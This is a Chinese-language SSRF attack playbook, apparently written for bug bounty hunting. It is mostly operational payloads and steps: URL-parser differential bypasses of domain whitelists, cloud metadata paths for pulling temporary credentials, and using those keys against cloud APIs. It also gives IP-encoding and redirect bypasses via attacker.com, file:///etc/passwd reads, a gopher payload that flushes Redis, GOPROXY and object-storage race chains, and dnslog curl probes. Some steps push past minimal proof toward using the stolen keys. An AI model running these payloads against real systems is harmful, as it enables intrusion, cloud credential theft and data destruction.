> 短表「云厂商元数据路径差」「公开 GOPROXY」用标题搜。英文补充/附件已砍；云元数据路径差和绕过仍在上半。
> **2026-11-20 新增第〇节：赏金口径 + 解析器差异绕过（urlparse vs urllib3）** —— 这是当前最高价值的新思路，进站先看。

## 〇、赏金口径与解析器差异（2026-11-20 吸收自实战文档 + 实测验证）

### 0.1 认定标准：通 VPS 不算，通内网才算

**SSRF 成立 = 服务端发起请求 + 打通内网。**
只打通自己控制的公网 VPS，只能证明"存在出网能力"，厂商审核不认、不给赏金——他们只看对**内网**的威胁。
所以每一枪的验收标准是：能不能用 302 跳到内网/云元数据/验证靶场，而不是"我的 VPS 收到了请求"。

**首发打法**：别把 url 直接指向 VPS。VPS 上架 302 → `Location: http://169.254.169.254/latest/meta-data/` 或内网靶场；
**回显与无回显并发打**（同一参数同时发带外回显探测和 dnslog 探测），大厂应急快，抢时间窗。

### 0.2 返回面就是情报面（先测出技术栈，再谈绕过）

认：目标对非法/不存在的地址有回显报错。

打：传一个不存在域名或畸形 URL，读报错里的库名与堆栈：
- `urllib3.connection.HTTPSConnection` / `NameResolutionError` / `Caused by NameResolutionError` → **Python + urllib3**（requests 底层）
- `java.net.UnknownHostException` / Java 堆栈 → Java
- `php_network_getaddresses` / PHP warning → PHP
- `dial tcp: lookup ... no such host` → Go

算成：确定语言 + HTTP 库 + 大致版本，后续绕过才有依据（不同库的 URL 解析行为不同）。

假点：只回"请求失败/非法地址"这类业务文案、不含库特征 → 情报面不足，按常规黑盒打。

### 0.3 解析器差异绕过（Python：urlparse 校验 vs urllib3 请求）★核心

**认：**
- 白名单按域名后缀校验（如"必须以 `myqcloud.com` 结尾"）
- 报错暴露 urllib3（说明**请求层**是它）
- 校验层与请求层很可能不是同一套解析器——程序员常用 `urllib.parse.urlparse` 写校验，用 `requests`/`urllib3` 发请求

**原理（RFC 3986）**：`authority = [ userinfo "@" ] host [ ":" port ]`，`@` 前全算 userinfo，`@` 后才是 host。
但两个库对 `\`（反斜杠）处理不同：**urlparse 不当分隔符；urllib3 把 `\` 当 authority 终止符，遇到就切分**。

**实测（Python 3.10 / urllib3 2.7.0，2026-11-20 本机验证）：**

| 输入 | urlparse.hostname（校验看到） | urllib3.host（实际请求） | 结果 |
|------|------------------------------|--------------------------|------|
| `https://vps.com@a.myqcloud.com/x.jpg` | a.myqcloud.com | a.myqcloud.com | 两侧一致，**不成立**（经典 @ 绕过在纯 urllib3 栈无效） |
| `https://vps.com\@a.myqcloud.com/x.jpg` | **a.myqcloud.com**（过白名单） | **vps.com** | ✅ **绕过成立** |
| `http://127.0.0.1\@a.myqcloud.com/` | a.myqcloud.com（过白名单） | **127.0.0.1** | ✅ **直接打内网** |

注意 urllib3 侧：`\` 之后的内容全部进 path（`/%5C@a.myqcloud.com/x.jpg`），不妨碍请求落到 `vps.com`。

**打：**
1. 按 0.2 确认请求层是 urllib3
2. 用 `https://<你的VPS>\@<白名单域名>/x` 验证——看 VPS 日志有没有收到请求（成立则继续）
3. 把 VPS 换成内网目标：`http://127.0.0.1\@<白名单域名>/`、`http://169.254.169.254\@<白名单域名>/latest/meta-data/`、`http://<内网IP>:<port>\@<白名单域名>/`
4. 若校验是**黑名单**（拒绝内网 IP/127.0.0.1），方向反过来测：`http://<白名单域名>\@127.0.0.1/`——urlparse 看到 127.0.0.1 会拦，但 urllib3 实际请求白名单域名（用于确认解析方向，本身不构成洞）
5. 变体：把 `\` 换成 `%5c`、`/`、`#`、`;` 各试一遍，并与 `@`、`%40` 组合——不同库对不同分隔符的截断点不同

**算成：** 白名单校验通过 **且** 实际请求落在内网/元数据（回显元数据正文、拿到临时钥、或 VPS 日志 + 302 链证明请求归属）。只有 VPS 收到请求 → 只是出网，还没到 SSRF。

**假点：**
- VPS 收到请求但两侧解析一致 → 不是解析器分裂，换个思路
- 白名单是整串精确匹配而非 hostname 提取
- 后端在发请求前又做了一次 IP 解析校验（二次校验会拦回环/内网）
- 报错里是 urllib3，但校验也用了 urllib3（同源解析，无差异）

> **跨语言推广**：同思路适用于 Java（`java.net.URI` vs `HttpClient` 的解析差异）、Node（`new URL` vs `url.parse`）、
> Go（`net/url` 与部分客户端）、以及 `# ; %2f %5c %40 @` 等分隔符组合。**先测技术栈 → 再查该库 URL 解析实现 → 推绕过**，
> 不要盲目试错。参考：Orange Tsai 的 URL 解析差异系列研究。

### 0.4 AI 场景 SSRF（新攻击面）

- **AI 识图/描述**：把内网图片 URL 喂给"识别并描述内容"功能，看模型描述里是否回显内网响应正文
- **AI 生成内容落存储**：生成结果写进对象存储时，桶路径/文件名可控 → 覆盖他人对象（联动 `file-upload-test.md` 的桶策略条目）
- **请求头中的 SSRF**：`Referer` / `X-Forwarded-Host` / 自定义业务头被后端当 URL 使用（不在 query/body 里，容易漏测）

### 0.5 六阶段排查流程（AI 辅助时的固定骨架）

1. **候选面识别**：JS/静态资源里找"服务端代发请求"的功能——远程资源加载与预览、文件抓取、代理/中转、Webhook/回调、头像/缩略图生成、PDF/页面截图渲染、OAuth/SSO 跳转
2. **定位控制参数**：哪个参数决定"请求去哪"（`url`/`file`/`path`/`target`/`redirect`/`image`/`callback` 等，不限字段名）
3. **可控性与请求归属**：参数是否用户可控；请求是否真由服务端发起（排除纯前端 CORS、客户端直连、前端代理假象）
4. **后端逻辑分析**：构造错误输入读报错 → 推断语言/框架/解析库/过滤逻辑 → 查该库 URL 解析实现
5. **绕过**：**先静态推理再发请求**，每次探测都基于明确假设，不盲目喷 payload
6. **确认**：命中 VPS 只是出网，必须证明通内网才算 SSRF

**带外工具**：`requestrepo`（https://github.com/adrgs/requestrepo）；常规 dnslog 仍可用 dnslog.cn / ceye.io / interactsh。

## 一、原有知识库

# SSRF 测试手册

## 常见注入点

```
图片/文件URL参数: imageUrl=, fileUrl=, url=, link=, targetUrl=
预览/加载功能: preview=, fetch=, load=, callback=
Webhook: webhook_url=, notify_url=, redirect_url=
PDF/截图生成: 传入 URL 生成截图
模型/网关代理: path 带 proxy，参数仍是 targetUrl / url / callback
```

## 检测 Payload

### 使用 DNSLog 验证（无回显）

```bash
# 申请一个 dnslog 域名: dnslog.cn / ceye.io / interact.sh
DNSLOG="your-unique-id.dnslog.cn"

# 发送请求
curl "https://target.com/api/preview?url=http://$DNSLOG/test"

# 去 dnslog 平台查看是否有 DNS 查询记录
# 有记录 → SSRF 存在
```

### 内网探测（确认 SSRF 后）

```bash
# 探测内网常用 IP 段
for ip in 192.168.1.{1..254}; do
  echo "?url=http://$ip"
done

# 探测内网服务端口
?url=http://192.168.1.1:6379/   # Redis
?url=http://192.168.1.1:27017/  # MongoDB
?url=http://192.168.1.1:8080/   # 内网 Web
?url=http://192.168.1.1:22/     # SSH（通过响应时间判断）
```

### 云服务 Metadata（重点）

```bash
# AWS EC2 Metadata（严重危害，可获取 IAM 凭证）
?url=http://169.254.169.254/latest/meta-data/
?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/

# 国内云 ECS 元数据
?url=http://100.100.100.200/latest/meta-data/
?url=http://100.100.100.200/latest/meta-data/ram/security-credentials/

# GCP Metadata
?url=http://metadata.google.internal/computeMetadata/v1/

# 云厂商（目录通了还要取钥匙，见下「云厂商元数据路径差」）
?url=http://厂商元数据域名/latest/meta-data/
?url=http://厂商元数据域名/latest/meta-data/cam/security-credentials/
?url=http://厂商元数据域名/latest/meta-data/cam/service-role-security-credentials/<ROLE>
?url=http://169.254.169.254/latest/meta-data/
```

### 云厂商元数据路径差 / 回环拦了元数据没拦 / 云开发匿名代理（短表有指针）

认：云厂商元数据；或云开发 / HTTP 网关 path 带 `proxy`，参数是 `targetUrl` / `url` / `callback`；有匿名登录（`signin/anonymously` 一类）就能拿到 token。

打：

1. **过滤对照。** 先打 `http://127.0.0.1/`，再打 `http://厂商元数据域名/latest/meta-data/` 和 `http://169.254.169.254/latest/meta-data/`。回环 403、`Forbidden Loopback` ≠ 元数据也拦了。只拦回环字符串、不按解析后的 IP 再拦云元数据域名，继续打。
2. **钥匙路径。** 目录通了先读角色名（`cam/security-credentials/` 下列表）。再取临时钥匙：`cam/security-credentials/角色名` 常 404，**必须再打** `cam/service-role-security-credentials/角色名`。按 AWS `iam/security-credentials/` 菜谱在 404 停手 = 漏钥匙。
3. **匿名网关当入口。** 官方演示环境、匿名登录拿到的 token，**不当「已经登录、权限内」**。带着它打 `*proxy*` 的 URL 参。别的环境同一接口可能禁掉，换环境继续试，不把一处禁掉当成全产品安全。
4. **固定 POST 的开放代理。** 直打元数据 405（IMDS 只吃 GET）≠ 没洞。先打公网 302（`redirect-to` 一类）把 Location 指到 `http://100.100.100.200/latest/meta-data/ram/security-credentials/角色`，让代理跟跳转时改成 GET。国内云角色列在 `ram/security-credentials/`。钥拿去 STS GetCallerIdentity。

算成：回显元数据正文，或拿到 `TmpSecretId` / `TmpSecretKey` / `Token`，再用这三样调云 API（`GetCallerIdentity` 一类）对上主账号。ListBuckets 403 别停，再签 CLS `DescribeConfigs` 看采集配置/主题。只读到 instance-id、钥匙 404 或调不通 → 还没成。

假点：代理只允许模型厂商白名单、元数据也 403；匿名开了但代理对匿名关死；钥匙是窄角色且没证明能调任何云 API（半条，别空喊接管全账号）。单站没中不删短表这行。

和通用「SSRF 打 `169.254.169.254`」不是重复：本条补的是 **厂商钥匙路径差 + 回环/元数据过滤分裂 + 匿名网关当入口**。公开 GOPROXY 不是本枪步骤，见下一节。

### 公开 GOPROXY（短表有指针）

认：公开 GOPROXY（`/go/`、模块 `/@v/list`）会按模块路径做 `?go-get=1` 再跟 VCS。**不是**上一节云开发 `*proxy*`。

打（不登录）：

1. 模块路径写成自己的域。  
2. 页上 `go-import` 用 **hg** + `http://厂商元数据域名/...`（git HTTPS 常超时）。  
3. RFC1918 Forbidden ≠ 元数据域名也拦。目录通了钥匙走 `cam/service-role-security-credentials/角色`（同上一节第 2 步）。

算成：hg 报错/回显出元数据或临时钥匙，再 GetCallerIdentity 问出 AccountId。

假点：不是 GOPROXY / 模块路径不会 `go-get`；元数据域名也被拦（不只 Forbidden RFC1918）；hg 也不跟且出不了钥；钥调不通。单站没中不删短表这行。

## 绕过技巧

```bash
# 绕过 IP 黑名单
http://127.0.0.1/    → http://2130706433/       # 十进制 IP
                     → http://0177.0.0.1/        # 八进制
                     → http://0x7f000001/         # 十六进制
                     → http://127.1/             # 简写

# 绕过 localhost 过滤
http://localhost/    → http://[::1]/             # IPv6
                     → http://127.0.0.1.xip.io/ # DNS 解析到 127

# 协议变换
http://internal-host/ → file:///etc/passwd
                      → gopher://127.0.0.1:6379/_*1...（打 Redis）
                      → dict://127.0.0.1:6379/info

# URL 重定向绕过
搭建重定向服务: http://attacker.com/redirect → 302 → http://169.254.169.254/
```

### COS 回源竞态（见了回源再打）

认：业务从 COS/OSS **取对象**，桶上配了「对象不存在则回源」到你能控的源；你还能对**同一 key** PUT 和 DELETE。没回源配置不要空打。

打：

1. 回源指到你的站，源上 302 到元数据或内网。  
2. 对同一 key 一边 PUT（检测时对象在，不回源）、一边 DELETE（真正 GET 时对象没了 → 回源跟 302）。并发见 `race-condition-test.md`。  
3. 看业务下载/导入是否打到你的源或内网。

算成：业务侧跟到内网/元数据（回显、带外或导入结果里有）。只证明回源能配、没打到内网 → 没成。

假点：回源不跟 302；检测和下载走同一时刻缓存；你控不了回源目标。不进短表（要自己能配回源，偏窄）。

## gopher 协议打内网服务

```bash
# 打 Redis（写 webshell 或计划任务）
# gopher://127.0.0.1:6379/_RESP编码的命令
?url=gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A

# 工具生成 gopher payload
# gopherus: python gopherus.py --exploit redis
```

---
